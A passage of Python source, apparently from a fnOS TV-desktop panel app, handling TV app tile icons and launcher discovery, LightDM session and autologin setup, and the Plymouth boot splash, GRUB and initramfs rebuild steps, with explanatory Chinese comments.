    （例如 tv_tile.py --icon hongguo.png，但文件没拷过去）电视上就一直是
    占位方块，而且补图标逻辑还可能把它换成应用中心的生成图（绿底两个字）。
    """
    if not isinstance(entry, dict):
        return entry
    icon = str(entry.get("icon") or "").strip()
    # 注意：icon 为空也要往下走。1.10.1 之前这里直接 return，于是「本来就没写
    # icon」的条目永远拿不到兜底图标——老 tv_apps.json 里「直播 / 影视TV /
    # 音乐tv」正是这种，电视首页一直是纯色块 + 文字。
    path = ""
    if icon:
        path = icon if os.path.isabs(icon) else os.path.join(TV_ASSETS_DIR, icon)
        if os.path.isfile(path):
            return entry
        # 绝对路径 → 拷进 assets
        if os.path.isabs(icon) and os.path.isfile(icon):
            name = materialize_app_icon(entry.get("name") or "app", icon)
            if name:
                entry["icon"] = name
                return entry
    # 原生条目：用应用包自带图标兜底
    if str(entry.get("type") or "").strip().lower() == "native":
        src = native_app_icon_source(entry)
        if src:
            name = materialize_app_icon(entry.get("name") or "app", src)
            if name:
                entry["icon"] = name
                return entry
    # 自建入口：直接用随包的 assets 图标
    asset = builtin_icon_asset(entry)
    if asset:
        entry["icon"] = asset
        return entry
    entry.pop("icon", None)
    return entry


def backfill_app_icons(apps):
    """给清单里没有图标的条目补图标（应用中心已安装应用）。

    老条目是「首字方块」且只在新增时补过图标，新增一次之后就再也不会补；
    这里每次读清单都补一遍，缺什么补什么，已经有的不动。
    """
    if not isinstance(apps, list):
        return 0
    refreshed = 0
    for app in apps:
        try:
            if refresh_entry_icon(app):
                refreshed += 1
        except Exception:
            pass

    def _icon_exists(a):
        icon = str(a.get("icon") or "").strip()
        if not icon:
            return False
        path = icon if os.path.isabs(icon) else os.path.join(TV_ASSETS_DIR, icon)
        return os.path.isfile(path)

    # 注意：icon 字段有值但文件其实不在 assets 里（历史遗留/拷贝失败）也要重补，
    # 否则电视上永远显示首字方块。判断标准是「文件真的存在」。
    # 原生条目同样要补：它的 icon 可能写着 hongguo.png 这种「文件根本不存在」
    # 的名字（手写/历史遗留），不补就永远画首字方块。
    need = [a for a in apps if isinstance(a, dict) and not _icon_exists(a)]
    if not need:
        return refreshed
    src_by_name = {}
    try:
        for item in discover_installed_apps():
            src = item.get("icon_src") or ""
            if src and os.path.isfile(src):
                src_by_name[item["name"]] = src
    except Exception:
        return 0
    fixed = 0
    for app in need:
        src = src_by_name.get(app.get("name"))
        if not src and str(app.get("type") or "").lower() == "native":
            src = native_app_icon_source(app)
        if not src:
            # 自建入口（影视TV / 直播 / 音乐tv）：用随包的 assets 图标，
            # assets 里没有同名文件时才真的放弃。
            asset = builtin_icon_asset(app)
            if asset:
                app["icon"] = asset
                fixed += 1
                continue
            # 实在找不到来源：清掉坏文件名，省得每次都重试
            if str(app.get("icon") or "").strip():
                app.pop("icon", None)
                fixed += 1
            continue
        name = materialize_app_icon(app["name"], src)
        if name:
            app["icon"] = name
            fixed += 1
    return fixed + refreshed


def _manifest_display_name(pkg_dir, pkg):
    """manifest 里的 display_name，没有就包名。"""
    man = os.path.join(pkg_dir, "manifest")
    if os.path.isfile(man):
        for line in open(man, encoding="utf-8", errors="ignore"):
            if line.strip().lower().startswith("display_name"):
                return line.split("=", 1)[1].strip() if "=" in line else ""
    return pkg


def _native_tv_runner(pkg, base_root="/var/apps"):
    """应用自带的电视端启动器，没有就空。

    约定写法是 target/bin/<包名>-run（音乐TV 就这么写的），但第三方自己做的
    原生应用会自己起名——红果TV 是 fn-hongguo-tv-run。包里只要有一个可执行
    的 *-run 就认，优先和包名同名的那个。
    """
    if not pkg:
        return ""
    base = os.path.join(base_root, pkg, "target", "bin")
    strict = os.path.join(base, pkg + "-run")
    if os.path.isfile(strict) and os.access(strict, os.X_OK):
        return strict
    try:
        names = sorted(os.listdir(base))
    except OSError:
        return ""
    for name in names:
        path = os.path.join(base, name)
        if name.endswith("-run") and os.path.isfile(path) and os.access(path, os.X_OK):
            return path
    return ""


def _pkg_webconfig_ports():
    """包名 → 它在 ui/config 里注册的端口（网页入口端口）。"""
    out = {}
    for pkg_dir in glob.glob("/var/apps/*"):
        pkg = os.path.basename(pkg_dir)
        conf = os.path.join(pkg_dir, "target", "ui", "config")
        try:
            with open(conf, encoding="utf-8") as fh:
                ui = json.load(fh)
        except (OSError, ValueError):
            continue
        entries = ui.get(".url") if isinstance(ui, dict) else None
        if not isinstance(entries, dict):
            continue
        for ent in entries.values():
            port = str((ent or {}).get("port") or "").strip()
            if port.isdigit():
                out.setdefault(int(port), pkg)
    return out


def fix_webconfig_tiles(apps):
    """把「指向应用配置页」的磁贴改成起它的电视客户端，返回改了几条。

    真机 laomi 2026-12-08：点首页「音乐TV」，打开的是 fn-music-tv 的
    webconfig（18631）——设置服务器账号、音效、外观的那一屏，不是在放音乐。
    这条磁贴是面板按 ui/config 的 protocol+port 生成的网页入口，而该应用自带
    target/bin/fn-music-tv-run（它的 tv_tile.py 示例也写着 --cmd 这个）。
    判据收紧到「网址端口正好是该包注册的端口」+「包里有 <包名>-run」，
    满足才就地换成 native，名字和图标都保留。
    """
    ports = _pkg_webconfig_ports()
    fixed = []
    for app in apps or []:
        if not isinstance(app, dict) or str(app.get("type") or "") == "native":
            continue
        url = str(app.get("url") or "")
        m = re.search(r":(\d+)(?:/|$)", url)
        if not m:
            continue
        pkg = ports.get(int(m.group(1)))
        runner = _native_tv_runner(pkg) if pkg else ""
        if not runner:
            continue
        app.pop("url", None)
        app["type"] = "native"
        app["cmd"] = runner
        fixed.append(str(app.get("name") or pkg))
    if fixed:
        log("电视清单：%d 条网页入口改回客户端（%s）" % (len(fixed), "、".join(fixed)))
    return len(fixed)


def discover_installed_apps():
    """列出「已安装、且能在电视上用网页打开」的应用。

    用户只需要在上层按名字选，不用填 URL/图标：
      name    显示名（来自 manifest/display_name 或 ui/config 的 title）
      url     入口（内置项用 {nas} 占位；第三方用统一网关前缀）
      icon    assets 里的图标文件名（已知的填好，未知留空 → 启动器画首字方块）
      icon_src 应用自带图标绝对路径（保存时拷进 assets）
    """
    out = []
    seen = set()

    def _add(name, url, icon="", icon_src="", source="", extra=None):
        if not name or name in seen:
            return
        seen.add(name)
        entry = {"name": name, "url": url, "icon": icon,
                 "icon_src": icon_src, "source": source}
        if extra:
            entry.update(extra)
        out.append(entry)

    for item in BUILTIN_TV_APPS:
        # 原生入口（有声有色的那种，比如我们自带的影视TV）没有 URL，不能用
        # tv_app_available 判活：它拿 url 去猜包名，空 url 会被当成「可用」，
        # 于是没部署成功也会冒出一个点了没反应的磁贴。这里改成看入口文件在不在。
        if str(item.get("type") or "").strip().lower() == "native":
            cmd = str(item.get("cmd") or "")
            if not (cmd and os.path.isfile(cmd)):
                continue
            _add(item["name"], "", item.get("icon", ""), "",
                 item.get("source", ""), {"type": "native", "cmd": cmd})
            continue
        if not tv_app_available(item.get("url")):
            continue
        _add(item["name"], item.get("url", ""), item.get("icon", ""), "",
             item.get("source", ""))

    for pkg_dir in sorted(glob.glob("/var/apps/*")):
        pkg = os.path.basename(pkg_dir)
        if pkg in OWN_APP_NAMES or pkg in TV_APPS_SKIP_PKGS:
            continue
        ui_conf = os.path.join(pkg_dir, "target", "ui", "config")
        if not os.path.isfile(ui_conf):
            # 纯原生电视应用（红果TV 这类）根本没有网页面板，也就不写
            # ui/config。以前这里直接 continue，用户在面板里翻遍整个列表也
            # 找不到它——应用装了、桌面上却没有，只能靠 tv_tile.py 手工注册。
            # 包里带 *-run 启动器的就是按电视规范做的，按原生候选列出来。
            runner = _native_tv_runner(pkg)
            if not runner:
                continue
            _add(_manifest_display_name(pkg_dir, pkg), "", "",
                 native_app_icon_source({"cmd": runner}), "应用中心",
                 {"type": "native", "cmd": runner})
            continue
        try:
            with open(ui_conf, encoding="utf-8") as fh:
                ui = json.load(fh)
        except (OSError, ValueError):
            continue
        entries = ui.get(".url") if isinstance(ui, dict) else None
        if not isinstance(entries, dict):
            continue
        display = _manifest_display_name(pkg_dir, pkg) if pkg else ""
        for _key, ent in entries.items():
            if not isinstance(ent, dict):
                continue
            title = ent.get("title") or display or pkg
            # 有些包把 title 写成模板串，这种直接用不了，退回包名
            if not isinstance(title, str) or "$" in title or "{" in title:
                title = display or pkg
            if not isinstance(title, str) or "$" in title or "{" in title:
                title = pkg
            # 自带电视客户端的应用（目前只有音乐TV）：ui/config 里注册的端口
            # （18631）是它的配置页，点开是一屏设置项，不是在放音乐。应用自己
            # 在 target/bin 下放了 <包名>-run 当电视端启动器，它的 tv_tile.py
            # 也是按这个 cmd 建磁贴，有它就以客户端为准。
            runner = _native_tv_runner(pkg)
            if runner:
                _add(title, "", "", find_app_icon(pkg_dir, ent), "应用中心",
                     {"type": "native", "cmd": runner})
                continue
            path = ent.get("url") or ""
            if not path:
                prefix = ent.get("gatewayPrefix") or ""
                path = (prefix.rstrip("/") + "/") if prefix else ""
            # 应用自己监听端口的（ui/config 里写了 protocol+port，比如夸克网盘
            # http/18600、url "/"）：网关没有它的路径，直接连它自己的端口。
            # 用 {nashost} 占位，启动器会替换成 NAS 主机名。
            port = str(ent.get("port") or "").strip()
            proto = (ent.get("protocol") or "http").strip().lower() or "http"
            if port:
                if not path.startswith("/"):
                    path = "/" + path
                url = "%s://{nashost}:%s%s" % (proto, port, path)
            elif not path or path == "/":
                # 入口是 / 又没有端口：这条 entry 只是占位，跳过
                continue
            else:
                url = ("{nas}" + path) if path.startswith("/") else path
            icon_src = find_app_icon(pkg_dir, ent)
            _add(title, url, "", icon_src, "应用中心")
    return out


def get_running_desktop():
    """当前是否跑着 TV 桌面（以进程表为准：配置说开着不等于真在跑）。"""
    try:
        _ps = subprocess.run(["ps", "-eo", "args"], stdout=subprocess.PIPE,
                             timeout=10).stdout.decode("utf-8", "replace")
        for _ln in _ps.splitlines():
            _a = _ln.strip()
            if _a.startswith("/usr/bin/fnos-tv-launcher") or _a.endswith("fnos-tv-launcher"):
                return "tv"
    except Exception:
        pass
    return ""


def tv_launcher_ready():
    """启动器文件是否就位且可执行（面板状态用，只看磁盘事实）。"""
    return os.path.exists(TV_LAUNCHER) and os.access(TV_LAUNCHER, os.X_OK)


GREETER_STATE = "/var/lib/lightdm/.cache/lightdm-gtk-greeter/state"


def set_greeter_last_session(de):
    """把 lightdm-gtk-greeter 记住的「上次会话」改成指定桌面。

    真机实测（用户反馈「切来切去一直都在 LXDE」）：面板切换桌面后
    lightdm 重启出登录界面，greeter 会预选它自己记的 last-session
    （state 文件里往往是切换前的旧会话），用户输密码登录就又进了
    旧桌面——default-session 只对自动登录生效，管不到手动登录的预选。
    所以切完桌面必须同步改写这个 state。"""
    sid = de_session_id(de)
    if not sid:
        return
    try:
        try:
            with open(GREETER_STATE, encoding="utf-8") as fh:
                lines = fh.readlines()
        except OSError:
            lines = ["[greeter]\n"]
        out, found = [], False
        for ln in lines:
            if ln.startswith("last-session="):
                out.append("last-session=%s\n" % sid)
                found = True
            else:
                out.append(ln)
        if not found:
            if out and not out[-1].endswith("\n"):
                out[-1] += "\n"
            out.append("last-session=%s\n" % sid)
        os.makedirs(os.path.dirname(GREETER_STATE), exist_ok=True)
        atomic_write(GREETER_STATE, "".join(out), mode=0o644)
        log("greeter 预选会话已设为 %s" % sid)
    except Exception as exc:
        log("写 greeter state 失败：%s" % exc)


def ensure_session_entry(de="tv"):
    """写 /usr/share/xsessions 下的会话入口。

    lightdm 的 autologin-session 认的是这个文件名。文件不在时 lightdm 会报
    「Failed to find session configuration <id>」并退回登录界面——真机踩过：
    卸载(保留配置)删掉入口文件后 lightdm 被任何东西拉起一次，就停在登录框，
    之后即便重装、配置写回来了，那次已经起来的 greeter 也不会自己换成桌面。
    """
    path = DE_SESSION_FILE.get(de)
    if not path:
        return False
    if os.path.exists(path):
        return True
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
        atomic_write(path, TV_XSESSIONS_BODY, mode=0o644)
        log("已补齐桌面会话入口 %s" % path)
    except OSError as exc:
        log("写会话入口失败：%r" % (exc,))
        return False
    return True


def strip_autologin():
    """只摘掉 drop-in 里的自动登录项，保留 root 登录等其它设置。

    删会话入口的地方必须一起摘，否则留下的是一个指向不存在会话的自动登录。
    """
    try:
        with open(LIGHTDM_DROPIN, encoding="utf-8") as fh:
            lines = fh.read().splitlines()
    except OSError:
        return False
    kept = [ln for ln in lines
            if not ln.startswith(("autologin-user=", "autologin-user-timeout=",
                                  "autologin-session="))]
    if kept == lines:
        return False
    try:
        atomic_write(LIGHTDM_DROPIN, "\n".join(kept) + "\n")
        log("已摘掉指向已删除会话的自动登录配置")
    except OSError as exc:
        log("摘自动登录配置失败：%r" % (exc,))
        return False
    return True


def lightdm_dropin_body(root_login, de="tv"):
    """生成我们的 lightdm drop-in 正文（不含日志）。"""
    body = ""
    if root_login == "1":
        body += ("greeter-show-manual-login=true\n"
                 "greeter-hide-users=false\n"
                 "greeter-allow-guest=false\n")
    sid = de_session_id(de)
    if not sid:
        return body
    body += "sessions-directory=/usr/share/xsessions\n"
    body += "default-session=%s\n" % sid
    login_user = read_conf().get("user", "")
    if login_user and login_user != "root":
        body += "autologin-user=%s\n" % login_user
        body += "autologin-user-timeout=0\n"
        body += "autologin-session=%s\n" % sid
    return body


def ensure_lightdm(root_login, de="tv"):
    """登录管理器配置：面板身份交给 helper（它读的是刚写好的桌面配置）。"""
    if not am_root():
        rc, _out = helper("desktop-apply", timeout=30)
        return rc == 0
    return _ensure_lightdm_root(root_login, de)


def _ensure_lightdm_root(root_login, de="tv"):
    log("配置登录管理器 LightDM ...")
    if not apt_install(BASE_PKGS):
        return False
    # 卸载时写下的「回退会话」必须清掉，否则重装后它仍然生效：
    # 登录会话会被判成 xfce，lightdm 停在登录界面而不自动进电视桌面。
    try:
        stale = "/etc/lightdm/lightdm.conf.d/50-fnos-desktop-uninstall.conf"
        if os.path.exists(stale):
            os.unlink(stale)
            log("已清除卸载时写入的登录回退配置")
    except OSError:
        pass
    ensure_lightdm_override()
    ensure_pam_systemd()
    # 先落会话入口，再写自动登录：顺序反了就会出现「autologin-session 指向
    # 一个还不存在的会话」，lightdm 当场退回登录界面。
    ensure_session_entry(de)
    if root_login == "1":
        log("已允许手动输入用户名登录（含 root）。")
    # 把所选桌面设为默认会话：装了多个桌面时，greeter 不预选的话用户
    # 很容易登进别的桌面，误以为「装的不是我要的那个」。
    # 会话 ID 取 .desktop 文件名，不是显示名——见 de_session_id()。
    sid = de_session_id(de)
    if sid:
        log("已将默认登录会话设为 %s。" % sid)
        # 自动登录：电视没有键盘，停在登录界面等于开不了机。按配置的登录
        # 用户启用自动登录，开机/重启都能直接落到 TV 桌面。
        login_user = read_conf().get("user", "")
        if login_user and login_user != "root":
            log("已启用自动登录：用户 %s，会话 %s" % (login_user, sid))
    body = lightdm_dropin_body(root_login, de)
    if body:
        atomic_write(LIGHTDM_DROPIN, "[Seat:*]\n" + body)
    elif os.path.exists(LIGHTDM_DROPIN):
        os.unlink(LIGHTDM_DROPIN)
        log("已恢复 LightDM 默认（不允许 root 直接登录）。")
    return True




def stop_user_session_units(user):
    """停掉图形会话遗留的用户级 systemd 单元。

    linger=yes 时用户 systemd 实例不会随会话退出，GNOME 拉起的 gvfs / at-spi /
    tumblerd 等会留下来。它们在桌面关闭后没有任何用途，逐个停掉（不动用户下载类
    服务，那些由系统级 systemd 管理）。
    """
    if not user:
        return []
    try:
        uid = int(run(["id", "-u", user], timeout=8)[1].strip())
    except (ValueError, IndexError):
        return []
    units = ("at-spi-dbus-bus.service", "gvfs-daemon.service",
             "gvfs-metadata.service", "gvfs-udisks2-volume-monitor.service",
             "tumblerd.service", "gpg-agent.service")
    stopped = []
    for unit in units:
        rc, _ = run(["runuser", "-u", user, "--", "env",
                     "XDG_RUNTIME_DIR=/run/user/%d" % uid,
                     "systemctl", "--user", "stop", unit], timeout=15)
        if rc == 0:
            stopped.append(unit)
    return stopped


def lightdm_pullers():
    """反向依赖里、会把 lightdm 一起拉起来的服务单元。

    实测坑：fnOS 自带的 x11vnc.service 里有 Wants=lightdm.service 且
    WantedBy=multi-user.target，所以只要它开着，开机必然进图形界面。
    """
    if not systemd_probe():
        return []
    rc, out = run(["systemctl", "list-dependencies", "--reverse", "lightdm.service",
                   "--plain", "--no-pager"], timeout=12)
    if rc != 0:
        return []
    units = []
    for line in out.splitlines()[1:]:
        name = line.strip().split(" ")[0]
        if not name.endswith(".service") or name == "lightdm.service":
            continue
        # 只处理 /etc 下由本机定义的单元，不碰 /lib 里的发行版/关键服务
        frag = run(["systemctl", "show", "-p", "FragmentPath", "--value", name],
                   timeout=8)[1].strip()
        if frag.startswith("/etc/systemd/system/"):
            units.append(name)
    return units


def disable_pullers():
    """停用并禁用会把桌面拉起来的服务（记录下来，便于恢复）。"""
    units = lightdm_pullers()
    if not units:
        return []
    conf = read_conf()
    done = [u for u in conf.get("disabled_units", "").split(",") if u]
    stopped = []
    for unit in units:
        log("停用依赖桌面的服务：%s" % unit)
        if unit not in done:
            systemctl("disable", unit, timeout=25)
            done.append(unit)
        systemctl("stop", unit, timeout=30)
        stopped.append(unit)
    conf["disabled_units"] = ",".join(done)
    write_conf(conf)
    return stopped


def restore_pullers():
    """恢复本应用曾经停用的服务。"""
    conf = read_conf()
    units = [u for u in conf.get("disabled_units", "").split(",") if u]
    if not units:
        return []
    restored = []
    for unit in units:
        log("恢复服务：%s" % unit)
        systemctl("enable", unit, timeout=25)
        systemctl("start", unit, timeout=30)
        restored.append(unit)
    conf["disabled_units"] = ""
    write_conf(conf)
    return restored


# ---- 启动画面（plymouth） ------------------------------------------------
# 从通电到桌面画出来有十几秒：先 BIOS/内核，再 lightdm 起 X，最后启动器才
# 画出首页。中间任何一段没有东西顶着，用户看到的就是黑屏，很容易以为机器
# 没开机。所以装一个自家主题，一直顶到 X 起来。
PLYMOUTH_THEME_NAME = "fnos-tv"
PLYMOUTH_THEME_ROOT = "/usr/share/plymouth/themes"
PLYMOUTH_THEME_DIR = os.path.join(PLYMOUTH_THEME_ROOT, PLYMOUTH_THEME_NAME)
PLYMOUTH_CONF = "/etc/plymouth/plymouthd.conf"
PLYMOUTH_BAK = "/var/lib/fnos-desktop/plymouth-theme.bak"
# 安装要重建 initramfs，卸载时的还原（cmd/uninstall_init 生成的那支脚本）
# 也要重建一次。两边同时跑就是在并发写同一个 initrd —— 实测能把
# /boot/initrd.img-* 写坏，开机直接进不去系统。所以同一时刻只允许一个：
# 这里用 flock(2)，卸载脚本用 flock(1)，同一个锁文件。
PLYMOUTH_LOCK = "/var/lib/fnos-desktop/plymouth.lock"
# plymouth-quit 默认挂在 multi-user 上，和 display-manager 是并行的：X 一抢到
# DRM，splash 就没了，而此时桌面还没画出来。让它排在 lightdm 之后、再多顶
# 两秒，衔接处就不会出现「先黑一下、再亮」。
PLYMOUTH_QUIT_DROPIN = "/etc/systemd/system/plymouth-quit.service.d/fnos-tv.conf"

# 重建 initramfs 的产物落地：真机第一次装主题时 update-initramfs -u -k all
# 跑了 3 分 18 秒，全挡在「步骤 16」里。后台安装队列因此一直占着，用户紧接着
# 发的第二次升级被「已有安装任务在运行」直接拒掉，桌面还停在登录框。
# splash 只在下次开机生效，当场不等它没有任何副作用，所以改成后台跑。
PLYMOUTH_REBUILD_LOG = "/var/apps/%s/var/plymouth-rebuild.log" % APP
PLYMOUTH_REBUILD_UNIT = "fnos-tv-plymouth-rebuild"
# 升级时主题会被卸载侧的还原器删掉：安装不能等，改成排这个后台任务补回来。
PLYMOUTH_APPLY_UNIT = "fnos-tv-plymouth-apply"

PLYMOUTH_CONFIG_BODY = """# 由飞牛TV桌面写入：把默认启动主题指向本应用的主题。
# 卸载时会还原成安装前记录的主题（%s）。
[Daemon]
Theme=%s
""" % (PLYMOUTH_BAK, PLYMOUTH_THEME_NAME)


def plymouth_lock(timeout=120):
    """串行化「改启动主题」这件事，返回可用的文件对象（用完关掉即解锁）。

    拿不到锁就等，最多 timeout 秒；超时也照常继续——宁可冒险并发一次，
    也不能让安装卡死在一步日志上。
    """
    import fcntl
    os.makedirs(os.path.dirname(PLYMOUTH_LOCK), exist_ok=True)
    fh = open(PLYMOUTH_LOCK, "a+")
    deadline = time.time() + timeout
    while True:
        try:
            fcntl.flock(fh.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
            return fh
        except OSError:
            if time.time() >= deadline:
                log("等待启动画面锁超时 %ss，继续执行（可能并发重建 initramfs）"
                    % timeout)
                return fh
            time.sleep(0.5)


def plymouth_present():
    for p in ("/usr/sbin/plymouthd", "/sbin/plymouthd", "/usr/bin/plymouth"):
        if os.path.exists(p):
            return True
    return False


def plymouth_active():
    """plymouthd 现在是不是在跑（ping 得通）。"""
    if not plymouth_present():
        return False
    rc, _out = run(["plymouth", "--ping"], timeout=8)
    return rc == 0


def splash_begin():
    """安装 / 首次启动期间先把显示器占住。

    全新机器上从「点了安装」到「桌面画出来」有两三分钟，中间显示器只是一片
    黑或者控制台滚动——真机反馈就是「没看到开机画面，等一分钟直接进了桌面」。
    这里用同一个 plymouth 主题顶上去，装完再交给 X。

    只在当前没有桌面会话时做：升级安装时用户眼前的桌面是活的，plymouth 抢走
    DRM 会直接把它变黑。
    """
    if os.environ.get("FNOS_TV_NO_SPLASH"):
        log("FNOS_TV_NO_SPLASH 已设置，安装期间不占屏")
        return False
    if not plymouth_present():
        log("系统里没有 plymouth，安装期间不占屏")
        return False
    if not os.path.isdir(PLYMOUTH_THEME_DIR):
        log("启动主题尚未部署，安装期间不占屏")
        return False
    # 升级安装时桌面对着人呢，plymouth 一抢 DRM 屏幕上就黑了；只有「没有图形
    # 界面（全新机器）」才需要顶画面。
    if run(["systemctl", "is-active", "lightdm"], timeout=8)[1].strip() == "active":
        log("lightdm 已在运行，安装期间不占屏")
        return False
    if plymouth_active():
        log("plymouth 已在运行，沿用当前画面")
        return True
    rc, out = run(["plymouthd", "--mode=boot",
                   "--pid-file=/run/plymouth/pid"], timeout=30)
    if rc != 0:
        log("启动 plymouthd 失败 rc=%s：%s" % (rc, out.strip()[-200:]))
        return False
    rc, out = run(["plymouth", "show-splash"], timeout=20)
    if rc != 0:
        log("plymouth show-splash 失败 rc=%s：%s" % (rc, out.strip()[-200:]))
        run(["plymouth", "quit"], timeout=15)
        return False
    log("安装期启动画面已接管显示器")
    return True


def splash_end():
    """把显示器还给控制台 / X：plymouth 拿着 DRM 时 X 起不来。"""
    if not plymouth_present() or not plymouth_active():
        return
    run(["plymouth", "quit"], timeout=20)
    log("安装期启动画面已退出，显示器交给图形界面")


def ensure_plymouth_pkg():
    """没装 plymouth 就装上——否则整台机器连开机画面都没有。"""
    if plymouth_present() and pkg_installed("plymouth"):
        return True
    log("系统里没有 plymouth，尝试安装（开机画面需要它）")
    try:
        apt_install(["plymouth"])
    except Exception as exc:                       # noqa: BLE001
        log("安装 plymouth 异常：%r" % (exc,))
        return False
    if not plymouth_present():
        log("plymouth 仍未就绪，跳过启动画面（不影响桌面）")
        return False
    return True


def splash_prepare():
    """安装一开始就顶画面：装 plymouth、拷主题，不重建 initrd。

    重建 initrd 要好几分钟，那是安装中段的事；但用户点安装的头几分钟（装
    X、装桌面环境）同样是一片黑，这里先把主题摆好、splash 顶上去。
    """
    if os.environ.get("FNOS_TV_NO_SPLASH"):
        log("FNOS_TV_NO_SPLASH 已设置，安装期间不占屏")
        return False
    if run(["systemctl", "is-active", "lightdm"], timeout=8)[1].strip() == "active":
        log("lightdm 已在运行，安装期间不占屏")
        return False
    ensure_plymouth_pkg()
    if not plymouth_present():
        return False
    ok, _changed = deploy_plymouth_theme_files()
    if not ok:
        return False
    try:
        # 这次 plymouthd 立刻就用我们的主题；写进 initramfs 是后面那一步的事
        _write_plymouth_conf_theme(PLYMOUTH_THEME_NAME)
    except OSError as exc:
        log("写入启动主题配置失败：%r" % (exc,))
    return splash_begin()


GRUB_DEFAULT = "/etc/default/grub"
GRUB_CMDLINE_LINUX_DEFAULT = "GRUB_CMDLINE_LINUX_DEFAULT="


def add_splash_to_grub_line(line):
    """给 GRUB_CMDLINE_LINUX_DEFAULT 那一行补上 quiet splash。

    返回 (新行, 是否命中)。不是这一行就原样返回，注释、其它键一概不动。
    """
    s = line.strip()
    if not s.startswith(GRUB_CMDLINE_LINUX_DEFAULT):
        return line, False
    body = s[len(GRUB_CMDLINE_LINUX_DEFAULT):].strip()
    quote = ""
    if len(body) >= 2 and body[0] in ("'", '"') and body[-1] == body[0]:
        quote = body[0]
        body = body[1:-1]
    words = body.split()
    for word in ("quiet", "splash"):
        if word not in words:
            words.append(word)
    return GRUB_CMDLINE_LINUX_DEFAULT + quote + " ".join(words) + quote, True


def ensure_kernel_splash():
    """内核命令行没有 splash 时补上。

    plymouth 只有在命令行带 splash 时才画图，只写 quiet 的机器会退化成文字
    模式——主题装得再齐，屏幕上也是什么都没有。fnOS 部分版本就是只写 quiet。
    """
    try:
        with open("/proc/cmdline", encoding="utf-8") as fh:
            current = fh.read()
    except OSError:
        return True
    if "splash" in current.split():
        log("内核命令行已带 splash，开机画面可用")
        return True
    log("内核命令行缺少 splash（%s），补进 GRUB 配置" % current.strip()[:200])
    key = GRUB_CMDLINE_LINUX_DEFAULT
    try:
        with open(GRUB_DEFAULT, encoding="utf-8") as fh:
            lines = fh.read().splitlines()
    except OSError:
        log("读不到 %s，无法自动补 splash" % GRUB_DEFAULT)
        return False
    out = []
    done = False
    for line in lines:
        new_line, matched = add_splash_to_grub_line(line)
        out.append(new_line)
        done = done or matched
    if not done:
        out.append(key + '"quiet splash"')
    atomic_write(GRUB_DEFAULT, "\n".join(out) + "\n", mode=0o644)
    rc, res = run(["update-grub"], timeout=600)
    if rc != 0:
        rc, res = run(["grub-mkconfig", "-o", "/boot/grub/grub.cfg"],
                      timeout=600)
    if rc != 0:
        log("重建 grub 失败 rc=%s：%s" % (rc, res.strip()[-300:]))
        return False
    log("已把 quiet splash 写进内核命令行，重启后生效")
    return True


def _plymouth_theme_now():
    """读 plymouthd.conf 里当前生效的主题名，读不到返回空。"""
    try:
        with open(PLYMOUTH_CONF, encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if line.startswith("Theme="):
                    return line.split("=", 1)[1].strip()
    except OSError:
        pass
    return ""


def _write_plymouth_conf_theme(name):
    """直接改 plymouthd.conf：plymouth-set-default-theme 不可用时才走这条路。

    只重建 [Daemon] 段里的 Theme=，其余注释与配置原样保留——fnOS 的
    plymouthd.conf 里还留着 ShowDelay 之类的项，整份覆盖会丢。
    """
    lines = []
    try:
        with open(PLYMOUTH_CONF, encoding="utf-8") as fh:
            lines = fh.read().splitlines()
    except OSError:
        lines = []
    out = []
    done = False
    in_daemon = False
    for line in lines:
        s = line.strip()
        if s.startswith("[") and s.endswith("]"):
            in_daemon = (s == "[Daemon]")
        elif in_daemon and s.startswith("Theme="):
            out.append("Theme=" + name)
            done = True
            continue
        out.append(line)
    if not done:
        out.append("[Daemon]")
        out.append("Theme=" + name)
    atomic_write(PLYMOUTH_CONF, "\n".join(out) + "\n", mode=0o644)


def _spawn_systemd_oneshot(unit, script, desc):
    """把一段 shell 丢给 systemd 一次性跑完，立刻返回。

    固定 unit 名 + --collect：重复触发时 systemd 会拒掉第二次，那不是失败
    —— 同一件事已经在后台做了，再起一份只会排在锁上白等。
    """
    try:
        os.makedirs(os.path.dirname(PLYMOUTH_REBUILD_LOG), exist_ok=True)
    except OSError:
        pass
    rc, out = run(["systemd-run", "--unit=" + unit, "--collect", "--no-block",
                   "--property=Type=oneshot", "--", "/bin/sh", "-c", script],
                  timeout=30)
    if rc == 0:
        log("%s已排到后台（unit %s）" % (desc, unit))
        return True
    text = (out or "").strip()
    rc2, _ = run(["systemctl", "is-active", "--quiet", unit], timeout=10)
    if rc2 == 0 or "already" in text.lower() or "exists" in text.lower():
        log("%s已在后台排队（unit %s）" % (desc, unit))
        return True
    try:
        subprocess.Popen(["/bin/sh", "-c", script], start_new_session=True,
                         stdin=subprocess.DEVNULL,
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)
        log("systemd-run 失败（%s），改为后台进程执行：%s" % (text[:120], desc))
        return True
    except OSError as exc:
        log("%s起不来：%r" % (desc, exc))
        return False


def _spawn_plymouth_rebuild(reason=""):
    """把 initramfs 重建丢到后台跑一次，立刻返回。

    为什么必须后台：2.7.22 真机首次装主题，update-initramfs -u -k all 花了
    3 分 18 秒，整段时间都算在安装队列里，第二次升级直接被挡；而且这一步
    对「当前这台机器能不能用桌面」毫无影响 —— splash 要下次开机才生效。
    重建排队期间自己拿同一把 flock，和卸载脚本互斥，不会并发写 initrd。
    """
    script = (
        "exec 9>>%s\n"
        "flock -w 1200 9 || exit 0\n"
        'echo "$(date "+%%F %%T") 开始重建 initramfs%s" > %s\n'
        "update-initramfs -u -k all >>%s 2>&1\n"
        "rc=$?\n"
        'echo "$(date "+%%F %%T") 重建结束 rc=$rc" >>%s\n'
        % (PLYMOUTH_LOCK, ("：" + reason) if reason else "",
           PLYMOUTH_REBUILD_LOG, PLYMOUTH_REBUILD_LOG, PLYMOUTH_REBUILD_LOG)
    )
    return _spawn_systemd_oneshot(PLYMOUTH_REBUILD_UNIT, script,
                                  "initramfs 重建")


def _spawn_plymouth_apply(reason=""):
    """排一个后台任务：等锁释放 → 补部署主题 → 切主题并重建 initramfs。

    升级时 uninstall_init 的 restore-boot-splash 会先删掉
    /usr/share/plymouth/themes/fnos-tv、把默认主题还成 portrait，再重建
    initramfs（三分钟，全程持锁）。安装「步骤 16」不能等它，否则升级又被
    拖住；但也不能就这么跳过 —— 2.7.28 真机就是这么把开机画面弄丢的：
    装完主题目录已经没了，plymouthd.conf 停在 portrait。
    """
    panel_py = os.path.abspath(__file__)
    py = sys.executable or "/usr/bin/python3"
    script = (
